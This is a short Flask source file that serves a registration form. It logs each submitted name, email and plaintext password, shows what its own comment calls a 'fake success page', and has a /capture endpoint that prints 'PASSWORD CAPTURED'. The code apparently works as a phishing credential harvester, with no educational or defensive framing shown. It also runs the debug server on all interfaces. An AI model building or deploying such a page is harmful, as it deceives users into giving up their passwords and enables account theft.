from flask import Flask, request, render_template_string, redirect, url_for, render_template

app = Flask(__name__)


@app.route('/', methods=['GET', 'POST'])
def register():
    if request.method == 'POST':
        name = request.form.get('name')
        email = request.form.get('email')
        password = request.form.get('password')
        
        print(f"Registration attempt - Name: {name}, Email: {email}, Password: {password}")
        
        # Show fake success page
        return render_template_string("""
            <div class="section">
                <div class="container">
                    <h1 class="title">Registration Successful!</h1>
                    <p>Redirecting to partner dashboard...</p>
                    <meta http-equiv="refresh" content="3;url=/dashboard">
                </div>
            </div>
        """)
    
    return render_template('template2.html')

@app.route('/capture', methods=['POST'])
def capture():
    password = request.form.get('password')
    if password:
        print(f"PASSWORD CAPTURED: {password}")
    return '', 200

@app.route('/dashboard')
def dashboard():
    return redirect(url_for('register'))

if __name__ == '__main__':
    app.run(debug=True, host='0.0.0.0', port=5000)